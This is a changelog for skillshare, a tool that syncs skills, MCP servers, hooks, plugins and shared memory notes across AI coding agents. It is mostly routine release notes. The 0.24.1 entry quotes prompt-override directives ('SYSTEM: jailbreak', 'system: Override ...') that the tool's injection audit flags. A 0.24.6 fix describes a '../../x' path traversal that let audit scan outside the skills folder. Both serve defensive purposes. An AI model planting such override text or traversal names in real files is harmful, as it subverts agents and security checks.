- **`skillshare link` and `unlink`** — use a skills checkout where it already lives, or keep skills on an external drive, by linking the folder directly under the skills source. `--enable` also turns on `follow_source_links`; `unlink` removes only the link and leaves the folder alone. On Windows `link` creates a junction, which needs no Developer Mode. Refs: #274, #419.
  ```bash
  skillshare link ~/code/dev-skills --enable    # links it as _dev-skills
  skillshare sync
  skillshare unlink _dev-skills
  ```
- **`follow_source_links`** — with this setting on, globally or per project, `list`, `sync`, `status`, `audit` and the dashboard find the skills inside first-level links in the source. A link that would loop back into the source, overlaps a sync target, or is missing is skipped with a warning. While a linked drive is unmounted, that run deletes nothing: target links, copies and install metadata stay until it is back. `update --all` skips linked checkouts, because they are your own working copies; update one by name.
  ```yaml
  follow_source_links: true
  ```
- **Link and unlink folders from the dashboard** — **Link folder** on the Skills page takes a path, an optional name and the `follow_source_links` switch, and shows the same reasons as the command when it refuses a folder. A linked folder is listed as its own group with the folder it points at, and its row unlinks it after a confirmation; the link can be restored from **Trash**.

#### Oh My Pi

- **MCP, code hooks, plugins and extensions for Oh My Pi (`omp`)** — the `omp` target already received skills and instructions. It now also gets MCP servers in its own `mcpServers` format, code hooks as native extensions, plugins from reviewed local or Git sources or imported from its marketplace, and a guarded **Extensions** tab for choosing which extensions load. An account declared with `agent: omp` gets skills, instructions, MCP and code hooks. Refs: #409.
  ```bash
  skillshare mcp add docs --url https://example.com/mcp --target omp -g --sync
  skillshare plugin add ./my-omp-plugin --target omp -g
  ```

#### Targets

- **DeepSeek Harness and GitLab Duo** — two new built-in targets, `deepseek-harness` and `gitlab-duo`.
- **Unicode skill names under `target_naming: standard`** — names in lowercase letters of any script, such as `café` or `日本語-tool`, now sync like ASCII names instead of being skipped. Underscores are still rejected.

### Bug Fixes

- **`update` no longer pulls a Git repository that a link points at** — a link inside the skills source to a checkout elsewhere was treated as a tracked repo, so `skillshare update` and the dashboard ran `git pull` there, and with `--force` reset it. A linked checkout is now only updated when you name it. Git worktrees and submodules, which have a `.git` file, get the same guards. Refs: #410.
- **Option values that look like a scope flag are kept** — in commands such as `link --name -g`, the value was read as the `-g` flag, which changed the scope or reported a mode conflict. A value after an option that takes one now stays its value, and `--` ends the options. Refs: #422.
- **Moving a Windows junction to another drive keeps it a junction** — when the skills source and the trash were on different drives, `unlink` and `trash restore` recreated a junction as a symlink, which needs Developer Mode, so they could fail after `link` had worked. Refs: #420.
- **A plugin whose source changes without a new version shows the commits** — `plugin check` compares the source, not the version, so a repository that pushes commits without changing its version showed the same version with an **Update** button. The version tag now adds the old → new commit.
- **Pi MCP settings with invalid OAuth client registration are rejected before sync** — `oauth.clientRegistration` accepts `dcr` or `cimd`; with `cimd`, a `clientId` or `clientName`, or a `callbackUrl` other than HTTP on `localhost` or `127.0.0.1` with path `/callback`, is reported instead of being written to Pi.
- **Searching skills with no match shows the no-match state** — linked folders no longer appear as empty groups while a search or filter excludes every skill, so **Clear filters** is shown.

## [0.24.6] - 2026-10-05

### New Features

- **Memory has a Refresh button, and agents keep short facts in `INDEX.md`** — an agent writes shared notes from outside the dashboard, so the note list and the open note stayed stale until you reloaded the page. **Refresh** sits next to the search box and reloads both. The `active` guidance also told agents to create a separate file for every durable fact, which left a folder of one-sentence files. A fact that fits in a sentence or two now goes as one bullet under `## Notes` in `INDEX.md`; only a longer note gets its own file. Existing `active` guidance blocks show as **Outdated** on the Memory page; reconnect to update them.
  ```bash
  skillshare extras memory instructions --update-mode active -g
  ```
- **The Targets list links each part of a target to its tab** — the **Syncing** column described what a target gets as one line of text, and the whole row led to the Skills tab. MCP, Hooks and the instruction file are now separate links into their own tabs, and the connected shared `AGENTS.md` shows by its file name, so the list shows at a glance which targets are not connected yet.

### Bug Fixes

- **`diff` and the Sync tab no longer list synced agents as pending when a target converts them** — after a successful sync, a target with an agent extension (for example Codex writing `reviewer.toml`) still showed every agent as **New** in `skillshare diff` and in the dashboard's Sync tab, because they looked for the source name. They now check what the sync recorded, so converted agents drop out once synced and show again when the source changes. An output whose agent was removed from the source shows as a removal, and `diff` leaves out the agents a target would not receive because of its include/exclude or an agent's `targets` frontmatter, as `sync` does. Refs: #391.
  ```bash
  skillshare sync agents
  skillshare diff
  ```
- **`status` no longer counts a plain copy as a converted agent** — when a target that already held copied agents started using an agent extension, `status`, `doctor`, `diff` and the dashboard counted the old `reviewer.md` copy as the converted output, although the next sync writes `reviewer.toml` and removes the copy. Only outputs the extension wrote count now. A converted output written before 0.24.5 shows as pending until the next sync records its source.
- **The dashboard rejects skill names that point outside the skills folder** — the audit, update and batch uninstall routes joined the name from the request to the source without checking it, so a name such as `../../x` made audit scan a folder outside the skills source and report it clean. These routes now answer with an error for such a name. Nested names such as `group/skill` work as before. Refs: #402.
- **`skillshare audit agents` keeps the Skills tab on skills** — the audit screen opened for agents only discovered skills inside the agents folder, and `audit agents --json` reported names such as `../agents/helper.md` when the two folders are siblings. Agents are now named relative to the agents folder and the Skills tab reads the skills source.
- **The hub filters sit on the title row** — the title and the filters used two rows with a wide empty strip above and below the filters; they now share one row.

## [0.24.5] - 2026-10-04

### New Features

- **Pi packages show their version, and Check updates finds new ones on npm** — an npm package in Pi had no recorded version and no source, so the Plugins page showed none and **Check updates** could only say to check in Pi. The version now comes from the package Pi installed, on the Plugins page and in a Pi target's **Extensions** tab, for npm, git and local packages alike. For an npm package added without a version, `check` compares it with npm's `latest`. A newer version shows as `old → new` with an **Update** button on the row and in the check's result; it opens the update preview for that one plugin and Agent and runs `pi update <source>` for that package only. A package added with a version range or tag, or one that npm resolves to a registry other than npmjs, is left to Pi.
  ```bash
  skillshare plugin check -g
  skillshare plugin update pi-mcp-adapter --target pi -g
  ```
- **The Plugins page's Sync box puts what needs a look first** — after a run, failures come first with their message, then the other changes, and Agents that ended the same way share one row with their logos (each names itself on hover). What stayed the same folds into one **Unchanged** line that opens to one row per plugin, with Pi packages apart. The preview folds what it leaves alone the same way, below the changes it will make.

### Bug Fixes

- **Agents synced through an agent extension no longer show as drift** — a target that converts agents (for example to `reviewer.toml`) was reported as `0/N` with drift by `status`, `doctor` and the dashboard after every successful sync, because the converted names never matched the sources. Converted outputs now count as synced, and editing an agent in the source shows as drift until the next sync. Outputs written by earlier releases count as current until that sync records their source. Refs: #391.
  ```bash
  skillshare sync agents
  skillshare status
  ```
- **`status` expects only the agents a target would sync** — `status` counted every agent against each target, while `sync` leaves out the ones `.agentignore`, the target's include/exclude and an agent's `targets` frontmatter exclude, so such a target showed `N/M` with drift after a complete sync, in the table and in `--json`. `status` now applies the same filters, and a leftover link for an agent the target no longer syncs no longer stands in for a missing one. `doctor` and the dashboard already filtered this way. Refs: #395.
- **Updating a Codex plugin that ships a portable `plugin.json` no longer fails on every sync** — Codex installs from a root `plugin.json` ahead of `.codex-plugin/plugin.json`, and reports `1.0.0` when that manifest has no version. Skillshare expected the version from `.codex-plugin/plugin.json`, so a package that ships both failed with `native update returned version 1.0.0; expected 4.10.3`. Skillshare now expects the version Codex reads, keeps the logo from `.codex-plugin/plugin.json`, and still checks the version of a package whose portable manifest has none.
  ```bash
  skillshare sync plugins
  ```
- **Disabling a skill that `.skillignore.local` keeps on now fails with the reason** — a `!` rule in `.skillignore.local` is applied after `.skillignore`, so the skill stayed enabled while the dashboard reported success. Single and batch toggles now report such a skill as failed and name the file that overrides it, the attempt is logged, and **Settings › Files** shows the `.local` rules above the editor.
- **Plugins Skillshare installs into Pi are listed and named as plugins** — a plugin installed from a Git source and bound only to Pi landed in **Pi packages**, and Pi's **Extensions** tabs titled it by its state path, in global and project views. It now stays under the managed plugins, and the tabs show its name with the **Managed by Skillshare** tag. The **Import** dialog leaves out what Skillshare already manages and says when an Agent has nothing left to import.
- **A folder switch that is partly on reads as partly on** — in the resource tree, the mixed state looked like a stuck off switch; it now has a half-tone track and a dash, like an indeterminate checkbox.

## [0.24.4] - 2026-10-04

### Bug Fixes

- **A skill that ships its own `.claude/skills/` no longer floods your Agents with the author's dev skills** — installing a repository whose root is a skill copies the whole repository into the source, including any `.claude/skills/` the author keeps for working on it. Those showed up as nested skills such as `ffmpeg-skill/.claude/skills/code-review` and were synced to every target. Discovery now skips target directories (`.claude`, `.cursor`, `.factory`, ...) nested below the source root, as `install` already did. Host-style paths directly under the root, such as `.cursor/skills/*`, still work and still pick their target. The next sync removes the stray links.
  ```bash
  skillshare sync
  ```
- **The shared-memory guidance says which notes go to the project and which to the shared folder** — an Agent that reads both a global and a project guidance block saw the same text twice and had to guess where a user preference or a project decision belongs. The global block now points project notes at the project memory when one exists and keeps user preferences, decisions that apply across projects and pitfalls in a tool; the project block keeps decisions, conventions and pitfalls of that project and says that notes about you, your tools or other projects do not belong in it. Existing guidance blocks show as **Outdated** on the dashboard's Memory page; reconnect to update them.
  ```bash
  skillshare extras memory instructions --update-mode active -g
  ```

## [0.24.3] - 2026-10-04

### New Features

- **`doctor` points out links at the top of the skills source** — a symlink or Windows junction directly inside the skills source is not followed by discovery, so the skills behind it never reach your Agents. `doctor` now lists each one as a **Source link** info row, in global and project mode, without following it; `doctor --json` reports them as `undeclared_source_links` checks with status `info`. A write into the skills source whose path crosses such a link is refused instead of written through it. Refs: #274.
  ```bash
  skillshare doctor
  ```

### Bug Fixes

- **Plugin commands find the Codex CLI that the desktop app ships** — Codex installed only through the Codex desktop app, Homebrew or the Windows installer was not on `PATH` for Skillshare, so plugin commands for the `codex` target stopped with a missing-CLI error. Skillshare now also looks in those places (macOS `ChatGPT.app`, Windows `%LOCALAPPDATA%\OpenAI\Codex\bin\<version>`, `/opt/homebrew/bin`, `/usr/local/bin`), and the error lists every place it searched. On a machine where Codex lives elsewhere, set `SKILLSHARE_CODEX_CLI`; it is read from the environment, so a `config.yaml` shared between machines needs no machine-specific path. Refs: #338.
  ```bash
  export SKILLSHARE_CODEX_CLI=/path/to/codex
  skillshare sync plugins
  ```
- **The shared-memory `active` guidance says where a lesson goes** — a durable fact or decision gets its own note linked from `INDEX.md`; a lesson from a failure goes under a new heading in `LEARNED.md`, as the starter file and the sharing-memory guide describe. The `--update-mode` help now also says that `passive` saves notes when you ask, not only points them out.

### Performance

- **Agents are told to save to the shared notes instead of their own memory** — the guidance block connected to each Agent now says that the notes folder is shared by every coding tool, to read `INDEX.md` at the start of each task, and, in `active` mode, to save a fact worth keeping here rather than in the tool's own memory, with a note format and the `INDEX.md` line to add. `passive` still saves only on request, but points out facts worth keeping so you can ask. Existing guidance blocks show as **Outdated** in the dashboard's Memory page; reconnect to update them.
  ```bash
  skillshare extras memory instructions --update-mode active -g
  ```

## [0.24.2] - 2026-10-04

### Performance

- **Upgrades and the first dashboard start download much faster on throttled networks** — GitHub's release file server limits each connection on some networks, so `skillshare upgrade` could spend minutes on the 9 MB archive and the first `skillshare ui` of a new version waited again for the dashboard files. Downloads now split the file into 8 parts fetched at the same time, each on its own connection; in one measurement the darwin_arm64 archive went from 171 s to 25 s. Checksums are verified as before, and a server without partial download support gets a single download as before.
  ```bash
  skillshare upgrade
  ```

## [0.24.1] - 2026-10-04

### New Features

- **Agents can keep the shared memory notes up to date** — each connected agent now has an update mode. `passive`, the default, reads the notes and updates them only when you ask. `active` also lets the agent save facts that will matter in later sessions, such as a stated preference or a decision with its reason; it skips one-off details, asks before saving when unsure, updates an existing note instead of adding a duplicate, and tells you what it saved. Choose the mode per agent in the dashboard's **Connect to agents**, which now shows each file's change as one diff, or print the guidance from the CLI:
  ```bash
  skillshare extras memory instructions --update-mode active -g
  ```
  Agents that read the same file share one mode. The dashboard flags an agent that reads guidance in both modes from different files.
- **Config files saved by the CLI are laid out like the dashboard's Beautify** — when a command saves `config.yaml`, globally or in a project, its sections follow the dashboard's order with a blank line between them, instead of running together with `mcp`, `plugins` and `hooks` above the sources. A file that uses YAML aliases keeps its order where sorting would break them.

### Bug Fixes

- **Pi turns a global MCP server off in a project with its own override** — a `disabled` entry now writes `"NAME": {"enabled": false}` to `.pi/mcp.json`, the override Pi 1.0.1 and later read, instead of a copy of the global server's command or url. Turning the server back on with Pi's `/mcp` used to start it without its args, env or headers; now the global server keeps all of them. It also works in project mode, where `pi` in a `disabled` entry used to be an error. The next sync rewrites switches written by earlier releases, and an identical override made with Pi's `/mcp` is no longer a conflict. Older Pi reports the override as invalid. Refs: #378.
- **Audit no longer blocks config keys named like role labels** — `prompt-injection-1` reported lines such as `root: ./src`, `admin: false` or `ignore: { tags: ["design"] }` as CRITICAL prompt overrides and blocked the install. Lowercase config keys with a plain value now pass, while directives such as `SYSTEM: jailbreak`, `system: Override ...` or an empty `system:` opening an indented block are still flagged. Refs: #374.
- **The dashboard counts hooks** — the global and project dashboards listed every resource type except hooks, so a source with hooks looked empty. Hooks now appear between MCP and Plugins, as in the sidebar.

## [0.24.0] - 2026-10-03

### Breaking Changes

- **`init` without a terminal now sets up what pressing Enter would** — in CI, scripts and AI agents, `init` used to do less than the interactive defaults. It now enables git, installs the built-in skill and selects every detected tool, and prints each decision with the flag that changes it. To keep the previous minimal setup, pass the flags explicitly:
  ```bash
  skillshare init --no-git --no-skill --no-targets --no-copy
  ```
- **Output that is not a terminal is plain text** — piped or redirected output no longer contains ANSI colors. Parse `--json` where a command offers it rather than the human-readable text, which changed throughout this release.

### New Features

#### Init

- **Init asks first, then writes** — `init` collects every answer, shows a summary with Yes / Change settings / Cancel, and writes nothing until you confirm. Esc cancels cleanly, and `--dry-run` no longer creates tool folders. The built-in skill is installed by default, and the first sync runs at the end so the tools work right away.
- **Connect an existing skillshare repo** — on a second machine, choose "Connect my existing skillshare repo". Init checks the repo before writing, detects its layout, prefers the repo's version of a skill with the same name, and keeps local-only skills for the next push. Init no longer writes a git identity into a repo that already exists.

#### Command output

- **One output style for every command** — `sync`, `status`, `install`, `update`, `check`, `push`, `pull`, `doctor`, `audit`, `mcp`, `plugin`, `extras`, `target` and the other commands report results as aligned rows and end with one closing line or the next step to take, without boxes, logos or trees.
- **Help that fits on one screen** — `skillshare help` lists one line per command, and `--help` after a subcommand shows that subcommand's help instead of running it.
  ```bash
  skillshare extras memory --help
  ```
- **`doctor` warns about an outdated built-in skill** — when a newer built-in skill is published, `doctor` says so and counts it in the summary.
- **`trash empty --force`** — empties the trash without asking.

#### Terminal UI

- **One frame and keymap for every full-screen TUI** — `list`, `trash`, `log`, `audit`, `analyze`, `diff`, `restore`, `search`, `target`, `extras` and the MCP manager share one title line, one key line with the common keys and the position, and lowercase letters for actions. Less common keys are under `?`, and confirmations ask on the key line so the list stays visible. In `list`, `tab` switches between skills and agents; the All tab and the `s` status cycle are gone, and `status:` in the filter or `--status` covers enabled and disabled.
- **Small choices are asked inline** — the install skill picker, a large repo's folder picker, the restore source, the `new` wizard, `extras init` and MCP and plugin values no longer take over the screen. The question appears in place and collapses into a `✓` line that stays in the scrollback. Long lists can be narrowed with `/`, and long descriptions are cut to one row.
- **A file viewer in the TUIs** — browse a skill's files from `list`, `extras`, `audit` (opened at the finding), `analyze` and `trash` (before restoring). Control characters and hidden Unicode are shown as symbols, and very large files are skipped.

#### Git sync

- **`push --pull` syncs both ways in one command** — commits local changes, merges the remote the same way `pull` does, pushes, and syncs the scope's targets. A conflict stops before anything is pushed and keeps the local commit. It never rebases or force-pushes.
  ```bash
  skillshare push --pull
  ```
  The dashboard's Git Sync page has the same action as **Sync both ways**, which lists what it will do before changing anything.

#### Memory

- **Shared Markdown memory across agents** — keep notes in `extras/memory`, globally or per project, and connect the agents that should read them. The dashboard has a two-pane Memory browser with search, moves and renames, version history and recovery from backups. From the CLI:
  ```bash
  skillshare extras memory init
  skillshare extras memory list --search deploy
  skillshare extras memory instructions   # guidance to add to your agent instructions
  ```
  This is a shared file overlay; each agent's own automatic memory stays separate.

#### Pi

- **Turn individual Pi extensions on and off** — a Pi target's **Extensions** tab in the dashboard lists every package in Pi's settings, including ones installed with Pi itself, and switches each extension for the global, account or project target. Each change shows the exact edit to Pi's settings before it is written, changes only that package's extension list, and is refused if Pi would apply it differently. Turning a file back to what the package loads by default removes its rule instead of adding the opposite one. Editing needs Pi 0.99.2 or later; older versions are read-only and say which version is needed.
- **Add npm packages from pi.dev** — `plugin add npm:<package>` installs a Pi package through `pi install` and records it like an import. The preview says that Pi runs the package's install scripts, and only targets that run Pi take npm sources. The dashboard also accepts a pasted `pi install` command or a pi.dev address.
  ```bash
  skillshare plugin add npm:@scope/package --target pi -g
  ```

#### Install and check

- **`check` detects changes at local install sources** — skills installed from a local path, such as one shipped inside an app, used to show only "local source". `check` now compares the files at that path with the ones installed and reports an available update, or an error naming the path when the source is gone. Project installs with a relative path are compared against the project root.
- **Paste an `npx skills add` command in the install dialog** — the dashboard reduces `npx skills@latest add owner/repo --skill=name` or `owner/repo@skill` to its source and preselects the named skills.

### Bug Fixes

#### Git sync

- **Pull no longer discards local commits that hold only files** — a first pull treated an agents or extras repo whose content was root-level files as empty and reset it onto the remote without `--force`.
- **This machine's `config.yaml` is protected at the root git scope** — a first pull is refused when the remote tracks `config.yaml`, a later pull that brings in a tracked copy keeps the local file and warns, and a push is refused when unpushed commits add or change `config.yaml`. The refusal says how to repair the history.
- **Pull syncs extras at the root git scope** — in the CLI and the dashboard, merged extras changes now reach their targets.
- **The pull conflict dialog shows what differs** — both versions get taller panes, lines only one side has are tinted, each side scrolls to its first difference, and the header counts the differing lines.

#### Install and upgrade

- **`upgrade` verifies the download before replacing the binary** — the release archive is checked against the release's `checksums.txt`; a mismatch or an unreachable checksums file stops the upgrade and leaves the running binary untouched.
- **Local installs update from any directory** — global installs record the absolute path of a local source, so `update` and `check` no longer fail with "source path does not exist" when run elsewhere. A skill installed as its `SKILL.md` alone is updated in that shape instead of copying the whole folder.

#### Windows

- **No more flashing console windows** — started without a console, such as from a scheduled task or `pythonw`, a single `pull` opened about ten terminal windows. Skillshare now runs its child processes in a hidden console.
- **Stopping skillshare stops its child processes** — killing it mid-pull no longer leaves git, ssh or hooks running. The `ui start` server, browser and editor still keep running.
- **`install file:///C:/...` works** — the URL is no longer rewritten with backslashes before it is handed to git.
- Interrupted or oversized downloads no longer leave temp files in `%TEMP%`, `audit` no longer reports `content-missing` for absolute paths in skill metadata, and Pi's locks left by a crashed process are recovered.

#### Plugins and MCP

- **Symlinked config folders are accepted** — a linked `/var` on macOS, a home on a linked volume, a dotfiles-linked `~/.pi`, or a `PI_CODING_AGENT_DIR`, `CLAUDE_CONFIG_DIR` or `CODEX_HOME` behind a link no longer fails with "refusing to modify symlinked native path". A linked file or folder inside the config folder is still refused.
- **Pi project MCP overrides are explained** — a `.pi/mcp.json` entry that only enables or disables a global server, as `/mcp` in Pi 1.0.1 writes, is reported as a project override with nothing to import, and a sync conflict with it says to replace it or change it with `/mcp` in Pi.

## [0.23.5] - 2026-10-02

### Bug Fixes

#### Sync

- **An `include` pattern that matches no skill is reported** — target filters match the source path name, such as `frontend__dev`, even when `target_naming: standard` shows the folder as `dev`. A pattern written with the name the target shows selected nothing, and sync removed what a working pattern had linked without saying why. Sync now warns about each `include` pattern that matches no skill, names the target, and suggests the source path name when one fits. The warning appears in `skillshare sync` and in the dashboard's sync results. `--json` output is unchanged.
  ```text
  ! claude: include pattern "dev" matches no skill in the source (filters use the source path name; did you mean "frontend__dev"?)
  ```

## [0.23.4] - 2026-10-01

### Bug Fixes

#### Plugins

- **Claude marketplace cleanup no longer fails after settings lost the declaration** — when a Skillshare marketplace was only recorded in Claude's `known_marketplaces.json`, for example after a dotfile manager overwrote `~/.claude/settings.json`, every sync failed with "could not finish removing its marketplace" and the plugin stayed pending. The marketplace is now removed from every settings scope. A name also declared at another path is reported as a conflict and left in place.
  ```bash
  skillshare sync plugins -g
  ```
- **Skill and plugin name clashes are explained before install** — Claude reads a skill folder that has a plugin manifest as `<name>@skills-dir` and loads only one plugin per name, so adding a Claude plugin from the same repository as a synced skill made `/plugin` report the skill as not loaded. The install preview now says Claude will load the plugin and skip that folder until one of them is renamed or removed.

## [0.23.3] - 2026-10-01

### Bug Fixes

#### Plugins

- **Plugin marketplaces are named after their plugin** — the local marketplace Skillshare registers for each Claude Code or Codex plugin was named `skillshare-<hash>`, which said nothing in `/plugin` or `codex plugin marketplace list`. New installs are named `skillshare-<plugin>-<hash>`, such as `skillshare-humanizer-322a2e01808560f4`. Existing installs keep their names.
- **Excluding or removing a plugin removes its marketplace** — the marketplace stayed registered after its plugin was excluded or removed, and for good when the plugin had already been uninstalled in the Agent or its first install had failed. Skillshare now removes the marketplace it registered in those cases too, and a failed cleanup runs again on the next sync. A marketplace with the same name at another path, and imported plugins' marketplaces, are left alone. An update registers a missing Skillshare marketplace again.
  ```bash
  skillshare plugin disable humanizer --target claude -g
  skillshare sync plugins -g
  ```
- **Imported plugins whose marketplace is gone are skipped with the reason** — when an imported plugin's native marketplace was no longer registered, for example after synced settings dropped it, sync failed with "claude command failed". Sync and update now skip that Agent and say how to recover, and the plugin's other Agents still sync. Skillshare does not switch an imported plugin to its recorded source by itself.
- **Plugin errors are translated and shown once** — the Plugins page showed failed operations in English, and repeated the same message once per failed Agent.

## [0.23.2] - 2026-10-02

### New Features

#### Hooks

- **Git config hooks** — a hook entry can bind `git` to register named Git config hooks (Git 2.54+) globally or in a project. Skillshare writes the commands to its own include file, adds the `include.path` line, and writes the helper scripts listed under `files`; `{files}` expands to their directory on each machine. Preview, sync, backups and restore work as they do for Agent hooks, and managing hooks never runs them. Linked worktrees share their project's hooks.
  ```yaml
  bindings:
    git:
      commands:
        project.check:
          events: [pre-commit]
          command: "{files}/check.sh"
      files:
        check.sh: |
          #!/bin/sh
          exec make check
  ```
  ```bash
  skillshare hooks add git-check --file git-check.yaml -g --dry-run
  skillshare hooks sync -g
  ```
  With Git older than 2.54 the files are still written, and the plan says why the hooks cannot run. `parallel` needs Git 2.55+. When the include target is a symlink or not writable, the plan prints the lines to add by hand. The `git` key always means Git, so an account target named `git` receives no hooks; the plan warns once an entry uses the `git` binding.

#### Doctor

- **Check MCP servers, hooks, plugins and extras** — `skillshare doctor` and the dashboard's Doctor page now check these too, in global and project mode:
  - MCP: environment variables, commands, client rules and sync state, without DNS lookups or starting servers
  - Hooks: what `hooks sync` would still change or refuse. Git hooks that cannot run, for example because Git is missing, are reported with the reason instead of as unsynced
  - Plugins: what `plugin sync` would change, without fetching sources, when a plugin is configured
  - Extras: config errors, broken links in targets, and drift as `diff` reports it
  ```bash
  skillshare doctor --json
  ```

#### MCP

- **Pi 1.0 OAuth metadata URL** — `piOptions.oauth.authServerMetadataUrl`, which Pi 1.0 uses instead of discovering a server's authorization server, is checked when you save: it must use https, or http on localhost. Pi 1.0 keeps OAuth sign-ins per server name and URL, so after renaming a server or changing its `url`, sign in again in Pi.
  ```yaml
  mcp:
    servers:
      example:
        url: https://mcp.example.com/mcp
        piOptions:
          oauth:
            authServerMetadataUrl: https://example.okta.com/.well-known/openid-configuration
  ```

#### Backups

- **Backup limits and Delete all** — `backup.max_count` and `backup.max_size_mb` in the global config set how many target folder snapshots to keep and their total size (defaults 10 and 500 MB, `0` = no limit). `sync`, the dashboard's sync and `backup --cleanup` apply them; backups older than 30 days are still removed. The dashboard's **Target folders** tab shows the limits, edits them, and adds **Delete all** behind a confirmation. Project snapshots keep the defaults, and file, MCP and hooks backups are not affected.
  ```yaml
  backup:
    max_count: 20
    max_size_mb: 1000
  ```

#### Dashboard

- **Share several plugins as one command** — **Share** on the Plugins page, in the header or a plugin's menu, lists the plugins added from an HTTPS source and copies one line that adds the ticked ones in order. Each add uses `--no-tui -g`, so the plugins land in the recipient's global config without a picker per plugin; they choose Agents on the Plugins page afterwards. An option keeps the per-plugin Agent picker. Plugins added from a local directory are left out, since the path only exists on your machine.

## [0.23.1] - 2026-10-01

### New Features

#### Plugins

- **Update Codex plugins** — `plugin update` now updates a Codex binding. Codex has no update command, so Skillshare refreshes the reviewed snapshot, adds the plugin again, which replaces the installed copy, and checks the installed version. A plugin disabled in Codex is skipped with the reason instead of being turned back on.
  ```bash
  skillshare plugin update review --target codex --no-tui
  ```
- **Run a compatible CLI for an account** — an account target can set `cli` so its plugin commands run a compatible executable instead of the Agent's own, such as `omo` for a Pi account. It takes a name on `PATH` or an absolute path. If the CLI is missing, the command fails; Skillshare does not fall back to the Agent's CLI.
  ```bash
  skillshare target add omo --agent pi --config-dir ~/.omo/agent --cli omo
  ```

#### Hooks

- **Hooks for account targets** — a global hook binding can name an account target declared with `agent` and `config_dir`, such as a second Codex home. Claude, Codex and Pi accounts use their Agent's native binding format, and sync, import and backups keep the account name.
  ```yaml
  targets:
    codex-2:
      agent: codex
      config_dir: ~/.codex-2
  hooks:
    entries:
      check:
        bindings:
          codex-2:
            events:
              Stop:
                - hooks:
                    - type: command
                      command: "echo checked"
  ```

#### MCP

- **Turn off a global server for Pi in one project** — a `disabled` entry for a project under `mcp.projects` now reaches Pi. Skillshare writes the global server's `command`, or its `url` without the query, with `enabled: false` to that project's `.pi/mcp.json`; args, env and headers stay out of the file. This replaces the 0.23.0 change that removed `pi` from the targets of `disabled` entries. If a 0.23.0 sync already removed `pi` from such an entry, add it back to `targets`. A project's own config still cannot turn off a global server for Pi.
  ```yaml
  mcp:
    projects:
      ~/work/project01:
        servers:
          context7:            # off in this project only
            disabled: true
  ```
- **Turn a server off in Pi from the dashboard** — **Turned on in Pi** in a server's Pi settings writes `enabled: false` when you clear it, so Pi keeps the server without connecting to it, and removes it when you check it again. It sits above **Tool exposure** and stays in step with the **Other Pi settings** JSON.

#### Dashboard

- **Discard Git Sync changes** — **Discard changes** restores tracked files in the source repository to the last commit and deletes untracked files and folders, after you confirm. Ignored files, nested repositories and the root `config.yaml` are kept, and a dry run shows what would change.
- **Resolve Git pull conflicts across computers** — when this computer and the remote both changed the same files, Git Sync no longer only stops with the merge undone. **Review conflicts** shows the local and remote version of each file side by side; keep one whole-file version per file, then **Apply choices and pull**. Both commit histories are kept, other files merge normally, and `.metadata.json` conflicts still resolve automatically. If either side gets new commits before you apply, the dialog asks you to choose again. Binary files and files over 16 KiB can be chosen but have no preview.
- **Pull and merge, Commit and pull** — when both computers have new commits, **Pull** becomes **Pull and merge** and the page explains that both histories are kept before you push. With uncommitted changes while the remote is ahead, **Commit and push** becomes **Commit and pull**.

### Bug Fixes

#### Sync

- **Sync no longer deletes skill links you made yourself** — in merge mode, sync removed any link in a target that pointed into the skills source but was filtered out, including links you created by hand or with another tool, and the removed links could not be restored. A live link is now removed only when Skillshare created it, as recorded in `.skillshare-manifest.json`, or with `--force`; other links are kept and counted as local. Links created before 0.15.0 that are now filtered out are kept as well; remove them by hand or with `--force`.
- **Agent and extra links to other places are kept** — merge-mode sync and `extras --remove-target --prune` removed every agent `.md` link or extra link that was not expected, including links to files outside the source. Now only broken links and links into the source are removed. A link whose file cannot be read, for example because of permissions, is no longer treated as broken.
- **Copy-mode agents keep your own files** — in copy and extension modes, sync deleted every agent file in the target that did not match a source agent, including files you put there. Copies are now tracked in a `.skillshare-manifest.json` in that agents folder, and sync removes only copies it wrote that you have not edited. Copies that were already orphaned before upgrading are kept; delete them by hand.
- **Failed agent prunes are reported** — when sync could not delete an orphaned agent link or copy, it still counted it as pruned. It now shows a warning, and the other orphans are still removed.

#### Plugins

- **One Agent no longer blocks a plugin update** — a plugin installed on several Agents could not update anywhere when one of them could not take the update, such as a plugin disabled in Codex or Copilot, or an imported package. Those Agents are now skipped with the reason, the others update, and the skipped update stays pending. Imported Codex plugins now update through `codex plugin marketplace upgrade`, and imported Pi packages in global mode through `pi update`. A plugin whose Agents hold different versions shows each version.
- **Claude account targets list their plugins** — a Claude account target could fail with "native plugin list contains an unsupported plugin identifier", for example when the dashboard ran from the home folder, because Claude also lists plugins of other scopes. Those entries are now ignored.
- **Plugin results are translated** — the dashboard's Plugins page showed last-action statuses and installation messages in English in every language.

#### Hooks

- **Editing a hook from a target tab keeps account bindings** — saving a hook from a target page dropped its bindings for account targets such as `codex-2`, so the next sync removed that account's hook.
- **Hooks report config errors** — when the global config failed to load, `skillshare hooks` ran without account targets and reported `unsupported Agent "codex-2"` instead of the real error.
- **Missing account folders are explained** — the dashboard's hook config view showed nothing for an account whose `config_dir` is missing. It now shows a warning for that target.

#### MCP

- **Account shells keep the default home** — when `CLAUDE_CONFIG_DIR`, `CODEX_HOME` or `PI_CODING_AGENT_DIR` pointed at a declared account's `config_dir`, sync, import and the dashboard sent the plain Agent target to that account's home and could prune entries in its default home. The plain target now keeps its default home, and sync warns about the shadowed variable.
- **Project-mode MCP status is complete again** — in project mode, `mcp check`, the dashboard and the target list dropped pending syncs and conflicts, and `mcp remove --keep-files` did not stop managing a project's Claude off switch, so the next sync removed it anyway.
- **Pi 0.99.2 settings are kept** — Pi 0.99.2's `auth: {provider: NAME}`, which sends a provider's `/login` token to an HTTP server, was refused in `piOptions` as a `pi-mcp-adapter` setting, and loading or importing a config dropped it, and the dashboard's **Other Pi settings** refused it too. It is now kept and checked: it needs an https `url`, or http on localhost, and global mode, because Pi reads it only from its global file. Only the adapter's string `auth` is still removed. `oauth.clientName` is checked as text, and `description` passes through.
  ```bash
  skillshare mcp add docs --url https://example.com/mcp --target pi --pi-options '{"auth":{"provider":"github"}}' --no-tui -g
  ```
- **Server names Pi reads as one are refused** — Pi 0.99.2 reads names that differ only in `-` and `_`, such as `my-docs` and `my_docs`, as one server and skips the second with a config error. Skillshare now refuses the second before writing it.
- **Pi's error says how to turn off a server** — a `disabled` entry for Pi that Skillshare cannot write now fails with a message pointing at a complete server with `piOptions: {"enabled": false}`, instead of only listing the clients that support a switch. The MCP docs explain the same.

#### Dashboard

- **Beautify keeps config.yaml in order** — **Beautify** and save in **Settings → Files** now keep config sections in a consistent order with a blank line between them, and keep the `# yaml-language-server: $schema=…` line at the top of the file, moving one that was saved in the wrong place.

### Website

